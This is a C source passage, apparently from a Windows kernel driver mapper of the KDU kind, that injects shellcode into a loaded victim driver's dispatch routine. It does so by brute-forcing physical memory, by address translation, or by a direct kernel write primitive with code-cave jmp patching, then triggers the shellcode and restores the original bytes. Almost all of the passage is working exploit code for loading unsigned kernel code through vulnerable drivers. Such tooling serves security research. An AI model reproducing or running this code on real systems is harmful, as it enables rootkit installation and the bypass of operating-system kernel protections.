    if (originalEntry)
        supHeapFree(originalEntry);

    if (victimDeviceHandle) {
        NtClose(victimDeviceHandle);
        victimDeviceHandle = NULL;
    }

    return bSuccess;
}

/*
* KDUpMapDriverPhysicalBruteForce
*
* Purpose:
*
* Process shellcode write through physical memory bruteforce.
*
*/
BOOL KDUpMapDriverPhysicalBruteForce(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ScBuffer,
    _In_ ULONG ScSize,
    _In_ HANDLE ScSectionHandle,
    _In_ HANDLE ReadyEventHandle,
    _In_ PKDU_PHYSMEM_ENUM_PARAMS EnumParams
)
{
    BOOL bSuccess = FALSE;
    BOOL bKeepPatch = FALSE;
    ULONG stageState = KDU_STAGE_INIT;
    KDU_VICTIM_PROVIDER* victimProv = Context->Victim;
    HANDLE victimDeviceHandle = NULL;

    EnumParams->bWrite = TRUE;
    EnumParams->ccPagesFound = 0;
    EnumParams->ccPagesModified = 0;
    EnumParams->pvPayload = ScBuffer;
    EnumParams->cbPayload = ScSize;

    //
    // Archive is required to be able to undo the physical writes.
    //
    if (!KDUpPhysPatchesAlloc(EnumParams)) {

        supPrintfEvent(kduEventError,
            "[!] Cannot allocate physical patch archive, abort\r\n");

        return FALSE;
    }

    supPrintfEvent(kduEventInformation,
        "[+] Looking for %ws driver dispatch memory pages, please wait\r\n", victimProv->Name);

    if (supEnumeratePhysicalMemory(KDUPagePatchCallback, EnumParams)) {

        printf_s("[+] Number of pages found: %llu, modified: %llu\r\n",
            EnumParams->ccPagesFound,
            EnumParams->ccPagesModified);

        if (EnumParams->bPatchFailed || EnumParams->ccPagesModified == 0) {

            if (EnumParams->bPatchFailed)
                supPrintfEvent(kduEventError,
                    "[!] Physical write failed or signature too generic, rolling back\r\n");
            else
                supPrintfEvent(kduEventError,
                    "[!] Victim dispatch page was not found\r\n");

            KDURollbackPhysPatches(EnumParams);

        }
        else {

            //
            // Execute shellcode.
            //
            printf_s("[+] Executing shellcode\r\n");
            VpExecutePayload(victimProv, &victimDeviceHandle);

            if (victimDeviceHandle == NULL) {

                supPrintfEvent(kduEventError,
                    "[!] Victim device open failed, stager never invoked\r\n");

            }
            else {

                if (WaitForSingleObject(ReadyEventHandle, KDU_SHELLCODE_TIMEOUT_MS) != WAIT_OBJECT_0) {

                    supPrintfEvent(kduEventError,
                        "[!] Shellcode did not trigger the event within %lu ms.\r\n",
                        (ULONG)KDU_SHELLCODE_TIMEOUT_MS);

                    //
                    // Only roll back when the stager provably never ran. A
                    // successful device open already delivered IRP_MJ_CREATE
                    // to the patched dispatch, so restore is unsafe then.
                    //
                    if (KDUReadPayloadStageState(ScSectionHandle, &stageState) &&
                        stageState == KDU_STAGE_DONE)
                    {
                        supPrintfEvent(kduEventWarning,
                            "[~] Stager finished without signalling, restoring pages\r\n");
                    }
                    else {
                        bKeepPatch = TRUE;
                        supPrintfEvent(kduEventWarning,
                            "[~] Stager may be executing, leaving patched pages in place\r\n");
                    }

                }
                else {
                    bSuccess = TRUE;
                }
            }

            {
                NTSTATUS payloadStatus;

                payloadStatus = KDUShowPayloadResult(Context, ScSectionHandle, bSuccess);

                if (bSuccess && payloadStatus == STATUS_INVALID_PARAMETER)
                    bSuccess = FALSE;
            }

            if (bSuccess) {

                //
                // The stager reported completion, remove the traces. A short
                // delay lets the stager run past its own tail before the code
                // it is executing is restored.
                //
                if (KDUReadPayloadStageState(ScSectionHandle, &stageState) &&
                    stageState == KDU_STAGE_DONE)
                {
                    Sleep(250);
                    KDURollbackPhysPatches(EnumParams);
                }
            }
            else if (!bKeepPatch) {
                KDURollbackPhysPatches(EnumParams);
            }
        }
    }
    else {
        supPrintfEvent(kduEventError, "[!] Failed to enumerate physical memory.\r\n");
        KDURollbackPhysPatches(EnumParams);
    }

    //
    // Ensure victim handle is closed.
    //
    if (victimDeviceHandle) {
        NtClose(victimDeviceHandle);
        victimDeviceHandle = NULL;
    }

    KDUpPhysPatchesFree(EnumParams);

    return bSuccess;
}

/*
* KDUpMapDriverDirectVM
*
* Purpose:
*
* Process shellcode write through direct virtual memory write primitive.
*
*/
BOOL KDUpMapDriverDirectVM(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ScBuffer,
    _In_ ULONG ScSize,
    _In_ HANDLE ScSectionHandle,
    _In_ HANDLE ReadyEventHandle,
    _In_ ULONG_PTR TargetAddress,
    _In_ ULONG_PTR StagerAddress
)
{
    BOOL bSuccess = FALSE;
    BOOL bKeepPatch = FALSE;
    ULONG stageState = KDU_STAGE_INIT;

    BOOL usingCave = (StagerAddress != TargetAddress);
    BOOL wroteStager = FALSE, wroteEntryJmp = FALSE;

    KDU_PROVIDER* prov = Context->Provider;
    KDU_VICTIM_PROVIDER* victimProv = Context->Victim;
    HANDLE victimDeviceHandle = NULL;

    provReadKernelVM ReadKernelVM = prov->Callbacks.ReadKernelVM;
    provWriteKernelVM WriteKernelVM = prov->Callbacks.WriteKernelVM;

    //
    // Archive exactly what will be overwritten:
    //   cave mode   -> 5 entry bytes + ScSize cave bytes
    //   legacy mode -> ScSize entry bytes
    //
    BYTE  originalEntryJmp[5] = { 0 };
    PVOID originalStager = NULL, originalEntry = NULL;
    BOOL  haveEntryJmp = FALSE, haveStager = FALSE, haveEntry = FALSE;
    BYTE  jmpcode[5] = { 0xE9, 0x00, 0x00, 0x00, 0x00 };

    if (usingCave) {
        *(LONG*)&jmpcode[1] = (LONG)(StagerAddress - TargetAddress - 5);

        haveEntryJmp = ReadKernelVM(Context->DeviceHandle,
            TargetAddress,
            originalEntryJmp,
            sizeof(originalEntryJmp)) != FALSE;

        originalStager = supHeapAlloc(ScSize);
        if (originalStager) {
            haveStager = ReadKernelVM(Context->DeviceHandle,
                StagerAddress,
                originalStager,
                ScSize) != FALSE;
        }
    }
    else {
        originalEntry = supHeapAlloc(ScSize);
        if (originalEntry) {
            haveEntry = ReadKernelVM(Context->DeviceHandle,
                TargetAddress,
                originalEntry,
                ScSize) != FALSE;
        }
    }

    //
    // No rollback possible if we couldn't archive - refuse to patch.
    //
    if (usingCave ? (!haveEntryJmp || !haveStager) : !haveEntry) {
        supPrintfEvent(kduEventError, "[!] Cannot archive original victim bytes, refusing to patch\r\n");
        if (originalStager) 
            supHeapFree(originalStager);
        if (originalEntry)  
            supHeapFree(originalEntry);

        return FALSE; 
    }

    do {

        if (!WriteKernelVM(Context->DeviceHandle,
            StagerAddress,
            ScBuffer,
            ScSize))
        {
            supPrintfEvent(kduEventError, "[!] Error writing shellcode to the target driver, abort\r\n");
            break;
        }

        wroteStager = TRUE;

        if (usingCave) {
            printf_s("[+] Patching victim entry 0x%llX -> stager 0x%llX (jmp rel32 %ld)\r\n",
                TargetAddress, StagerAddress, *(LONG*)&jmpcode[1]);

            if (!WriteKernelVM(Context->DeviceHandle,
                TargetAddress,
                jmpcode,
                sizeof(jmpcode)))
            {
                supPrintfEvent(kduEventError, "[!] Error patching victim entry point, abort\r\n");
                break;
            }

            wroteEntryJmp = TRUE;
        }

        //
        // Fail-closed verification.
        //
        PVOID verifyBuffer = supHeapAlloc(ScSize);
        if (verifyBuffer == NULL) {
            supPrintfEvent(kduEventError, "[!] Cannot allocate verify buffer, abort\r\n");
            break;
        }

        BOOL verified = ReadKernelVM(Context->DeviceHandle,
            StagerAddress,
            verifyBuffer,
            ScSize) && RtlCompareMemory(verifyBuffer, ScBuffer, ScSize) == ScSize;

        supHeapFree(verifyBuffer);

        if (!verified) {
            supPrintfEvent(kduEventError,
                "[!] Shellcode readback mismatch at 0x%llX, refusing to execute\r\n", StagerAddress);
            break;
        }

        if (usingCave) {

            BYTE check[5];
            if (!ReadKernelVM(Context->DeviceHandle,
                TargetAddress,
                check,
                sizeof(check)) || RtlCompareMemory(check, jmpcode, sizeof(check)) != sizeof(check))
            {
                supPrintfEvent(kduEventError, "[!] Entry jmp readback mismatch, refusing to execute\r\n");
                break;
            }
        }

        printf_s("[+] Driver handler code modified\r\n");
        printf_s("[+] Executing shellcode\r\n");
        VpExecutePayload(victimProv, &victimDeviceHandle);

        if (victimDeviceHandle == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Victim device open failed, stager never invoked\r\n");

        }
        else {

            if (WAIT_OBJECT_0 != WaitForSingleObject(ReadyEventHandle, KDU_SHELLCODE_TIMEOUT_MS)) {

                supPrintfEvent(kduEventError,
                    "[!] Shellcode did not trigger the event within %lu ms.\r\n",
                    (ULONG)KDU_SHELLCODE_TIMEOUT_MS);

                //
                // Restoring the code the stager is executing would corrupt the
                // instruction stream. Only restore when it provably finished.
                //
                if (KDUReadPayloadStageState(ScSectionHandle, &stageState) &&
                    stageState == KDU_STAGE_DONE)
                {
                    supPrintfEvent(kduEventWarning,
                        "[~] Stager finished without signalling, restoring victim bytes\r\n");
                }
                else {
                    bKeepPatch = TRUE;
                    supPrintfEvent(kduEventWarning,
                        "[~] Stager may be executing, leaving the patch in place\r\n");
                }

            }
            else {
                bSuccess = TRUE;
            }
        }

        {
            NTSTATUS payloadStatus;

            payloadStatus = KDUShowPayloadResult(Context, ScSectionHandle, bSuccess);

            //
            // A validation failure inside the stager must not be reported as a
            // successful mapping.
            //
            if (bSuccess && payloadStatus == STATUS_INVALID_PARAMETER)
                bSuccess = FALSE;
        }

    } while (FALSE);

    //
    // Restore only bytes actually written, at their exact granularity.
    //
    if (wroteStager || wroteEntryJmp) {

        BOOL bRestore = FALSE;

        if (bSuccess) {

            //
            // The stager reported completion, remove the traces. A short delay
            // keeps the stager from running past its own tail after the code it
            // executes has been restored.
            //
            if (KDUReadPayloadStageState(ScSectionHandle, &stageState) &&
                stageState == KDU_STAGE_DONE)
            {
                Sleep(250);
                bRestore = TRUE;
            }

        }
        else if (!bKeepPatch) {
            bRestore = TRUE;
        }

        if (bRestore) {

            BOOL restored = TRUE;

            if (wroteEntryJmp && haveEntryJmp) {
                restored &= WriteKernelVM(Context->DeviceHandle,
                    TargetAddress,
                    originalEntryJmp,
                    sizeof(originalEntryJmp));
            }
            if (usingCave && wroteStager && haveStager) {
                restored &= WriteKernelVM(Context->DeviceHandle,
                    StagerAddress,
                    originalStager,
                    ScSize);
            }
            if (!usingCave && wroteStager && haveEntry) {
                restored &= WriteKernelVM(Context->DeviceHandle,
                    TargetAddress,
                    originalEntry,
                    ScSize);
            }

            printf_s(restored ? "[+] Victim bytes restored\r\n"
                : "[!] Could not restore victim bytes, expect instability\r\n");
        }
        else {
            printf_s("[!] Victim bytes intentionally left patched\r\n");
        }
    }

    if (originalStager)
        supHeapFree(originalStager);
    if (originalEntry)
        supHeapFree(originalEntry);

    if (victimDeviceHandle) {
        NtClose(victimDeviceHandle);
        victimDeviceHandle = NULL;
    }

    return bSuccess;
}

/*
* KDUMapDriver
*
* Purpose:
*
* Run mapper.
*
*/
BOOL KDUMapDriver(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ImageBase)
{
    BOOL bSuccess = FALSE;
    ULONG_PTR targetAddress = 0;
    PVOID pvShellCode = NULL;

    KDU_VICTIM_PROVIDER* victimProv;

    VICTIM_IMAGE_INFORMATION vi;
    VICTIM_DRIVER_INFORMATION vdi;
    KDU_PHYSMEM_ENUM_PARAMS enumParams;
    VICTIM_LOAD_PARAMETERS viLoadParams;

    ULONG dispatchOffset = 0;
    ULONG cbShellCode = ScSizeOf(Context->ShellVersion, NULL);

    FUNCTION_ENTER_MSG(__FUNCTION__);

#ifdef _DEBUG
    //
    // Debug builds compile the stager against a test import table and run it
    // once in user mode. Injecting that into the kernel always bugchecks, so
    // refuse to map anything.
    //
    supPrintfEvent(kduEventError,
        "[!] Debug build, driver mapping is unavailable, abort\r\n");

    return FALSE;
#endif

    victimProv = Context->Victim;

    do {

        viLoadParams.Provider = victimProv;

        //
        // Load victim driver.
        //
        if (VpCreate(victimProv,
            Context->ModuleBase,
            NULL,
            VpLoadDriverCallback,
            &viLoadParams))
        {
            printf_s("[+] Successfully loaded victim driver\r\n");
        }
        else {
            supShowWin32Error("[!] Cannot load victim target", GetLastError());
            break;
        }

        //
        // Query all required victim information.
        //
        RtlSecureZeroMemory(&vi, sizeof(vi));
        printf_s("[+] Query victim image information\r\n");

        if (VpQueryInformation(
            Context->Victim,
            VictimImageInformation,
            &vi,
            sizeof(vi)))
        {
            dispatchOffset = vi.DispatchOffset;

            //
            // Optional caller override of the signature-matched RVA (for stale signatures).
            // Currently unused.
            //
            if (Context->DispatchRva != 0) {
                ULONG overrideRva = (ULONG)Context->DispatchRva;
                printf_s("[+] Victim dispatch RVA override: 0x%lX (signature said 0x%lX)\r\n",
                    overrideRva, dispatchOffset);
                dispatchOffset = overrideRva;
                vi.DispatchOffset = overrideRva;
                vi.DispatchPageOffset = overrideRva & 0xfff;
                vi.JumpValue = (ULONG)(LONG)((overrideRva & ~0xfffu) - overrideRva - 5);
            }

            RtlSecureZeroMemory(&vdi, sizeof(vdi));
            printf_s("[+] Query victim loaded driver layout\r\n");

            if (VpQueryInformation(
                Context->Victim,
                VictimDriverInformation,
                &vdi,
                sizeof(vdi)))
            {
                printf_s("[+] Victim layout: base 0x%llX size 0x%lX, dispatch offset 0x%lX\r\n",
                    vdi.LoadedImageBase, vdi.ImageSize, dispatchOffset);

                if (vdi.ImageSize == 0 || (ULONGLONG)dispatchOffset + 5 > vdi.ImageSize) {
                    supPrintfEvent(kduEventError,
                        "[!] Dispatch offset 0x%lX outside victim image (size 0x%lX), abort\r\n",
                        dispatchOffset, vdi.ImageSize);
                    break;
                }

                //
                // Stager lands at the dispatch page head when it would cross a page, 
                // otherwise at the dispatch itself. Must fit the image.
                //
                if (Context->Provider->LoadData->RootTableFromLowStub ||
                    Context->Provider->LoadData->PreferPhysical)
                {
                    ULONG_PTR stagerRva;

                    if ((SIZE_T)vi.DispatchPageOffset + cbShellCode > PAGE_SIZE)
                        stagerRva = dispatchOffset - vi.DispatchPageOffset;
                    else
                        stagerRva = dispatchOffset;

                    if ((ULONGLONG)stagerRva + cbShellCode > vdi.ImageSize) {
                        supPrintfEvent(kduEventError,
                            "[!] Stager at rva 0x%llX (+0x%lX) past image end, abort\r\n",
                            (ULONG64)stagerRva, cbShellCode);
                        break;
                    }
                }

                targetAddress = vdi.LoadedImageBase + dispatchOffset;
            }
            else {
                supShowWin32Error("[!] Cannot query victim driver layout", GetLastError());
                break;
            }

        }
        else
        {
            supShowWin32Error("[!] Cannot query victim image information", GetLastError());
            break;
        }

        printf_s("[+] Victim target address 0x%llX\r\n", targetAddress);

        HANDLE sectionHandle = NULL, readyEventHandle = NULL;

        //
        // Prepare shellcode, signal event and shared section.
        //
        if (!KDUDriverMapInit(Context,
            ImageBase,
            &pvShellCode,
            &sectionHandle,
            &readyEventHandle))
        {
            break;
        }

        //
        // Select proper handling depending on exploitable driver type.
        //
        if (Context->Provider->LoadData->PhysMemoryBruteForce) {

            //
            // 1. Physical memory mapping via MmMapIoSpace(Ex)
            //
            RtlSecureZeroMemory(&enumParams, sizeof(enumParams));

            enumParams.DeviceHandle = Context->DeviceHandle;
            enumParams.ReadPhysicalMemory = Context->Provider->Callbacks.ReadPhysicalMemory;
            enumParams.WritePhysicalMemory = Context->Provider->Callbacks.WritePhysicalMemory;

            enumParams.DispatchSignature = Context->Victim->Data.DispatchSignature;
            enumParams.DispatchSignatureLength = Context->Victim->Data.DispatchSignatureLength;

            enumParams.DispatchHandlerOffset = vi.DispatchOffset;
            enumParams.DispatchHandlerPageOffset = vi.DispatchPageOffset;
            enumParams.JmpAddress = vi.JumpValue;

            bSuccess = KDUpMapDriverPhysicalBruteForce(Context,
                pvShellCode,
                cbShellCode,
                sectionHandle,
                readyEventHandle,
                &enumParams);
        }
        else
            if (Context->Provider->LoadData->RootTableFromLowStub || Context->Provider->LoadData->PreferPhysical) {
                //
                // 2. Physical section access type driver with virt2phys translation available.
                //
                bSuccess = KDUpMapDriverPhysicalTranslate(Context,
                    pvShellCode,
                    cbShellCode,
                    sectionHandle,
                    readyEventHandle,
                    &vi,
                    targetAddress);

            }
            else {
                //
                // 3. Direct VM write primitive available.
                //

                BOOL usingCave = FALSE;
                ULONG caveRva = 0;
                ULONG_PTR stagerAddress = targetAddress;

                if (KDUpFindCodeCave(Context->Victim->Data.VictimImage,
                    cbShellCode,
                    &caveRva))
                {
                    if ((ULONGLONG)caveRva + cbShellCode <= vdi.ImageSize) {
                        stagerAddress = vdi.LoadedImageBase + caveRva;
                        usingCave = TRUE;
                        printf_s("[+] Code cave: rva 0x%lX -> 0x%llX, shellcode 0x%lX bytes\r\n",
                            caveRva, stagerAddress, cbShellCode);
                    }
                    else {
                        supPrintfEvent(kduEventWarning,
                            "[~] Code cave 0x%lX outside victim image, using entry overwrite\r\n", caveRva);
                    }
                }
                else {
                    supPrintfEvent(kduEventWarning,
                        "[~] No code cave for 0x%lX bytes, using entry overwrite\r\n", cbShellCode);
                }

                if (!usingCave && (ULONGLONG)dispatchOffset + cbShellCode > vdi.ImageSize) {

                    supPrintfEvent(kduEventError,
                        "[!] No cave and 0x%lX bytes at rva 0x%lX run past image end, abort\r\n",
                        cbShellCode, dispatchOffset);

                    if (readyEventHandle)
                        CloseHandle(readyEventHandle);
                    if (sectionHandle)
                        NtClose(sectionHandle);

                    break;
                }

                bSuccess = KDUpMapDriverDirectVM(Context,
                    pvShellCode,
                    cbShellCode,
                    sectionHandle,
                    readyEventHandle,
                    targetAddress,
                    stagerAddress);

            }

        if (readyEventHandle)
            CloseHandle(readyEventHandle);
        if (sectionHandle)
            NtClose(sectionHandle);

    } while (FALSE);

    //
    // Cleanup.
    //
    if (VpRelease(victimProv, NULL)) {
        printf_s("[+] Victim released\r\n");
    }

    if (pvShellCode)
        ScFree(pvShellCode, ScSizeOf(Context->ShellVersion, NULL));

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bSuccess;
}
